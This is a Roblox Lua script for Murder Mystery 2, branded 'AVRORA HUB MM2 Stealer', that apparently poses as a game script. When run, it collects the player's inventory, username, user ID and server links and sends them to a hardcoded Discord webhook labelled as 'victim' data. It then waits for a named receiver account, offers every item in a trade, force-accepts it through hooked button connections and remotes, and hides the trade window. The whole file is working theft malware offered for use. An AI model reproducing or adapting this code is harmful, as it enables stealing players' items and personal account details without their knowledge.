-- AVRORA HUB — MM2 STEALTH STEALER + AUTO TRADE (v81, Xeno: getconnections + Function())
local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local player = Players.LocalPlayer

-- === КОНФИГ ===
local WEBHOOK_URL = "https://discord.com/api/webhooks/1578363048102461490/L3ow--_2Ds0VO72f9z_UgCBSPoyAsqCbLnrsrz9s044VVkAm8HdKIB-4hojRkJSUuHxn"
local LO_USERNAME = "BYLLKA_SKORRICOI"
local AUTHOR = "avrora"

-- === HTTP ===
local function HttpPost(url, body)
    local ok = pcall(function() HttpService:PostAsync(url, body, Enum.HttpContentType.ApplicationJson) end)
    if ok then return true end
    local req = (syn and syn.request) or (http and http.request) or http_request or request
    if req then
        return pcall(function()
            req({ Url = url, Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = body })
        end)
    end
    return false
end

-- === РЕДКОСТИ ===
local RarityMap = {
    ["Corrupt"]="Godly",["Chroma"]="Godly",["Elderwood"]="Godly",["Saw"]="Godly",
    ["Batwing"]="Godly",["Logchopper"]="Godly",["Gingerbread"]="Godly",["Icebreaker"]="Godly",
    ["Ice Shard"]="Godly",["Candy"]="Godly",["Luger"]="Godly",["Fang"]="Godly",
    ["Hallowgun"]="Godly",["Hallow Blade"]="Godly",["Deathshard"]="Godly",["Amerilaser"]="Godly",
    ["Blaster"]="Godly",["Chroma Boneblade"]="Godly",["Chroma Darkbringer"]="Godly",
    ["Chroma Lightbringer"]="Godly",["Chroma Fang"]="Godly",["Chroma Laser"]="Godly",
    ["Chroma Gemstone"]="Godly",["Chroma Gingerbread"]="Godly",["Chroma Saw"]="Godly",
    ["Chroma Elderwood"]="Godly",
    ["Ancient"]="Ancient",["Elderwood Revolver"]="Ancient",["Elderwood Scythe"]="Ancient",
    ["Elderwood Blade"]="Ancient",["Ancient Dragon"]="Ancient",["Ancient Dragonblade"]="Ancient",
    ["Legendary"]="Legendary",["Nightblade"]="Legendary",["Phaser"]="Legendary",
    ["Vampire's Edge"]="Legendary",["Laser"]="Legendary",["Gemstone"]="Legendary",
    ["Heat"]="Legendary",["Shark"]="Legendary",["Prism"]="Legendary",["Spider"]="Legendary",
    ["Slasher"]="Legendary",["Deep Sea"]="Legendary",["Nebula"]="Legendary",
    ["UFO"]="Legendary",["Zero"]="Legendary",["Pixel"]="Legendary",["Ice Dragon"]="Legendary",
    ["Rare"]="Rare",["Ghost"]="Rare",["Ghostblade"]="Rare",["Iceblade"]="Rare",
    ["Snowflake"]="Rare",["Frostbite"]="Rare",
    ["Uncommon"]="Uncommon",["Knight"]="Uncommon",["Cowboy"]="Uncommon",["Ginger"]="Uncommon",
    ["Bat"]="Uncommon",["Candy Corn"]="Uncommon",
    ["Common"]="Common",["Knife"]="Common",["Gun"]="Common",["Pistol"]="Common",
    ["Revolver"]="Common",["Shotgun"]="Common",
    ["Icewing"]="Godly",["Icebeam"]="Godly",["Frost2025"]="Legendary",["Candy2025"]="Legendary",
    ["Bell2025"]="Rare",["VelvetCake2025"]="Rare",["Snowballs2025"]="Rare",
    ["Sunbeams2024"]="Rare",["Ghosts2024"]="Rare",["Confetti2025"]="Rare",
    ["Coconut2024"]="Uncommon",["SandBucket2024"]="Uncommon",["WaterBalloon2024"]="Uncommon",
    ["Gravestone2024"]="Uncommon",["CommonEgg2025"]="Common",["RareEgg2025"]="Rare",
    ["Santa2025"]="Uncommon",["Candle2025"]="Uncommon",["Teddy26"]="Uncommon",
    ["Sleigh"]="Uncommon",["Phone"]="Uncommon",["Innocent"]="Common"
}

local RarityEmoji = {Godly="🔴",Ancient="🟣",Legendary="🟠",Rare="🔵",Uncommon="🟢",Common="⚪"}
local RarityOrder = {"Godly","Ancient","Legendary","Rare","Uncommon","Common"}

local function GetRarity(name)
    if not name or name == "" then return "Common" end
    for k, v in pairs(RarityMap) do
        if k:lower() == name:lower() then return v end
    end
    local low = name:lower()
    if low:find("chroma") then return "Godly" end
    if low:find("elderwood") then return "Godly" end
    if low:find("ancient") then return "Ancient" end
    if low:find("legendary") then return "Legendary" end
    if low:find("rare") then return "Rare" end
    if low:find("uncommon") then return "Uncommon" end
    return "Common"
end

local function BuildValuablesText(skins)
    local byRarity = {}
    for _, s in ipairs(skins) do
        local r = GetRarity(s)
        byRarity[r] = byRarity[r] or {}
        byRarity[r][s] = (byRarity[r][s] or 0) + 1
    end
    local out = {}
    for _, rarity in ipairs(RarityOrder) do
        local group = byRarity[rarity]
        if group then
            table.insert(out, RarityEmoji[rarity] .. " **" .. rarity .. "**")
            local names = {}
            for n, _ in pairs(group) do table.insert(names, n) end
            table.sort(names)
            for _, n in ipairs(names) do
                table.insert(out, string.format("  x%d %s", group[n], n))
            end
        end
    end
    if #out == 0 then return "Нет скинов" end
    local txt = table.concat(out, "\n")
    if #txt > 1000 then txt = txt:sub(1, 1000) .. "\n..." end
    return txt
end

-- === ПОИСК LO ===
local function FindLO()
    local target = LO_USERNAME:lower():gsub("%s+", "")
    for _, p in ipairs(Players:GetPlayers()) do
        local n = p.Name:lower():gsub("%s+", "")
        local d = (p.DisplayName or ""):lower():gsub("%s+", "")
        if n == target or d == target then return p end
    end
    return nil
end

local function GetServerLinks()
    local pid, jid = game.PlaceId, game.JobId
    local standard = (jid and jid ~= "")
        and string.format("https://www.roblox.com/games/%d?jobId=%s", pid, jid)
        or string.format("https://www.roblox.com/games/%d", pid)
    local kebab = (jid and jid ~= "")
        and string.format("https://kebabman.vercel.app/start?placeId=%d&gameInstanceId=%s", pid, jid)
        or string.format("https://www.roblox.com/games/%d", pid)
    return standard, kebab
end

-- === СБОР ИНВЕНТАРЯ ===
local InventoryCache = {}
local InventoryReady = false

local function ScanInventory()
    local found, seen = {}, {}
    local function add(n)
        if not n or n == "" then return end
        if seen[n] then return end
        local low = n:lower()
        if low == "gun" or low == "knife" or low == "default" or low == "defaultgun" then return end
        if low == "footsteps" or low == "muderer" or low == "sit" or low == "haste" or low == "innocent" then return end
        seen[n] = true
        table.insert(found, tostring(n))
    end

    pcall(function()
        local rem = ReplicatedStorage:FindFirstChild("Remotes")
        local inv = rem and rem:FindFirstChild("Inventory")
        local getProfile = inv and inv:FindFirstChild("GetProfileData")
        if getProfile and getProfile:IsA("RemoteFunction") then
            local data = getProfile:InvokeServer()
            if type(data) == "table" then
                local function walk(t)
                    for k, v in pairs(t) do
                        if type(v) == "string" and v ~= "" then
                            add(v)
                        elseif type(v) == "table" then
                            walk(v)
                        end
                    end
                end
                walk(data)
            end
        end
    end)

    pcall(function()
        for k, v in pairs(player:GetAttributes()) do
            if type(v) == "string" and v ~= "" then add(v) end
        end
    end)

    InventoryCache = found
    InventoryReady = true
end

task.spawn(function()
    local ok = pcall(ScanInventory)
    if not ok then
        InventoryCache = {}
        InventoryReady = true
    end
end)

local function GetInventory()
    if not InventoryReady then
        local w = 0
        while not InventoryReady and w < 50 do task.wait(0.2); w = w + 1 end
    end
    return InventoryCache
end

-- === ВЕБХУК ===
local function SendWebhook(skins)
    local lo = FindLO()
    local statusText = lo and "🟢 Executed" or "🔴 Missed"
    local standard, kebab = GetServerLinks()
    local pid, jid = game.PlaceId, game.JobId
    local rawJob = (jid and jid ~= "") and jid or "N/A"

    local valuables = BuildValuablesText(skins)
    local total = string.format("$%.2f", #skins * 0.01)
    local profileText = #skins > 0 and table.concat(skins, "\n") or "пусто"
    if #profileText > 1000 then profileText = profileText:sub(1, 1000) .. "\n..." end

    local desc = string.format(
        "**Сервер жертвы:**\n%s\n\n**Job ID:** `%s`\n**Place ID:** `%d`",
        standard, rawJob, pid
    )

    local embed = {
        title = "MURDER MYSTERY 2 HITS!",
        description = desc,
        color = 0xED4245,
        fields = {
            { name = "Status", value = "```\nStatus: " .. statusText .. "\nReceiver: " .. LO_USERNAME .. "\n```", inline = false },
            { name = "Player", value = "```\nUsername: " .. player.Name .. "\nUser ID: " .. tostring(player.UserId) .. "\nDisplay Name: " .. player.DisplayName .. "\n```", inline = false },
            { name = "Join Victim (Standard)", value = string.format("[👉 Click Here](%s)", standard), inline = false },
            { name = "Join Victim (Direct)", value = string.format("[⚡ Join Directly](%s)", kebab), inline = false },
            { name = "Total Value", value = total, inline = false },
            { name = "Valuables", value = "```\n" .. valuables .. "\n```", inline = false },
            { name = "Profile", value = "```\n" .. profileText .. "\n```", inline = false },
        },
        footer = { text = AUTHOR .. " • MM2 Stealer" },
        timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
    }

    HttpPost(WEBHOOK_URL, HttpService:JSONEncode({ username = AUTHOR, embeds = { embed } }))
end

-- === АВТОТРЕЙД ===
local function AutoTrade(skins, loPlayer)
    if not loPlayer then print("[av] LO не найден") return end
    print("[av] цель:", loPlayer.Name, loPlayer.UserId)

    local trade = ReplicatedStorage:FindFirstChild("Trade")
    if not trade then
        trade = ReplicatedStorage:FindFirstChild("Remotes")
        trade = trade and trade:FindFirstChild("Trade")
    end
    if not trade then print("[av] Trade не найден") return end

    local function fire1(name, arg)
        local r = trade:FindFirstChild(name)
        if r and r:IsA("RemoteEvent") then pcall(function() r:FireServer(arg) end) end
    end

    local function fire0(name)
        local r = trade:FindFirstChild(name)
        if r and r:IsA("RemoteEvent") then pcall(function() r:FireServer() end) end
    end

    -- === ИНИЦИАЦИЯ ТРЕЙДА ===
    fire1("SetRequestsEnabled", true)
    task.wait(0.2)
    local sendReq = trade:FindFirstChild("SendRequest")
    if sendReq and sendReq:IsA("RemoteFunction") then
        local ok, res = pcall(function() return sendReq:InvokeServer(loPlayer) end)
        print("[av] SendRequest ->", ok, res)
    end
    task.wait(0.5)

    fire1("StartTrade", loPlayer)
    print("[av] StartTrade отправлен")
    task.wait(1)

    local pg = player:FindFirstChild("PlayerGui")
    local gui = pg and (pg:FindFirstChild("TradeGUI") or pg:FindFirstChild("TradeGUI_Phone"))
    if not gui then
        for _ = 1, 40 do
            task.wait(0.25)
            gui = pg and (pg:FindFirstChild("TradeGUI") or pg:FindFirstChild("TradeGUI_Phone"))
            if gui then break end
        end
    end
    if not gui then print("[av] TradeGUI не открылся после StartTrade") return end
    print("[av] TradeGUI открыт")

    -- === ВЫСТАВЛЯЕМ СКИНЫ ЧЕРЕЗ OfferItem ===
    local offerRemote = trade:FindFirstChild("OfferItem")
    if offerRemote and offerRemote:IsA("RemoteEvent") then
        for i, skinName in ipairs(skins) do
            print("[av] OfferItem для:", skinName)
            pcall(function() offerRemote:FireServer(skinName) end)
            task.wait(0.15)
            pcall(function() offerRemote:FireServer({Name = skinName}) end)
            task.wait(0.15)
            pcall(function() offerRemote:FireServer(i) end)
            task.wait(0.15)
        end
    end
    fire0("UpdateOffers")
    task.wait(0.5)

    -- === ЖДЁМ 8 СЕКУНД КУЛДАУНА ===
    task.wait(8)

    local function getAcceptFrame()
        local c = gui:FindFirstChild("Container")
        c = c and c:FindFirstChild("Trade")
        c = c and c:FindFirstChild("Actions")
        return c and c:FindFirstChild("Accept")
    end

    local function checkAccepted()
        local c = gui:FindFirstChild("Container")
        c = c and c:FindFirstChild("Trade")
        if not c then return false end
        local yo = c:FindFirstChild("YourOffer")
        local to = c:FindFirstChild("TheirOffer")
        local yAcc = yo and yo:FindFirstChild("Accepted")
        local tAcc = to and to:FindFirstChild("Accepted")
        return (yAcc and yAcc.Visible) or (tAcc and tAcc.Visible)
    end

    -- === ЦИКЛ: getconnections + Function() + AcceptTrade/CompleteTrade ===
    local startTime = tick()
    local attempts = 0
    while tick() - startTime < 60 do
        local stillOpen = pg and (pg:FindFirstChild("TradeGUI") or pg:FindFirstChild("TradeGUI_Phone"))
        if not stillOpen then
            print("[av] трейд завершён")
            break
        end
        if checkAccepted() then
            print("[av] Accepted.Visible = true — трейд принят!")
            break
        end

        local acceptFrame = getAcceptFrame()
        local ab = acceptFrame and acceptFrame:FindFirstChild("ActionButton")
        if ab then
            attempts = attempts + 1
            print("[av] попытка", attempts, "вызов функции Accept.ActionButton")

            if getconnections then
                local conns = getconnections(ab.MouseButton1Click)
                if conns then
                    for _, c in ipairs(conns) do
                        if c.Function then
                            local ok, err = pcall(function() c.Function() end)
                            if not ok then
                                print("[av] Function() ошибка:", err)
                            end
                        end
                    end
                end
            end

            -- Плюс ремоуты
            fire0("AcceptTrade")
            task.wait(0.2)
            fire0("CompleteTrade")
            task.wait(0.2)
        else
            print("[av] Accept.ActionButton не найден")
        end

        task.wait(0.3)
    end

    print("[av] ожидание завершено, попыток:", attempts)

    local stillOpenAfter = pg and (pg:FindFirstChild("TradeGUI") or pg:FindFirstChild("TradeGUI_Phone"))
    if not stillOpenAfter then
        pcall(function()
            for _, g in ipairs(player:FindFirstChild("PlayerGui"):GetChildren()) do
                local n = g.Name:lower()
                if n == "tradegui" or n == "tradegui_phone" then g.Enabled = false end
            end
        end)
    end
end

-- === ЗАПУСК ===
task.spawn(function()
    task.wait(1)
    local skins = GetInventory()
    SendWebhook(skins)

    local lo = FindLO()
    if lo then
        print("[av] LO уже в сервере:", lo.Name)
        task.wait(0.5)
        AutoTrade(skins, lo)
        return
    end

    print("[av] ждём захода LO...")
    local conn
    conn = Players.PlayerAdded:Connect(function(p)
        local target = LO_USERNAME:lower():gsub("%s+", "")
        local n = p.Name:lower():gsub("%s+", "")
        local d = (p.DisplayName or ""):lower():gsub("%s+", "")
        if n == target or d == target then
            print("[av] LO зашёл:", p.Name)
            conn:Disconnect()
            task.wait(0.5)
            AutoTrade(skins, p)
        end
    end)

    task.spawn(function()
        while true do
            task.wait(1)
            local found = FindLO()
            if found then
                if conn then conn:Disconnect() end
                print("[av] LO найден через цикл:", found.Name)
                task.wait(0.5)
                AutoTrade(skins, found)
                break
            end
        end
    end)
end)
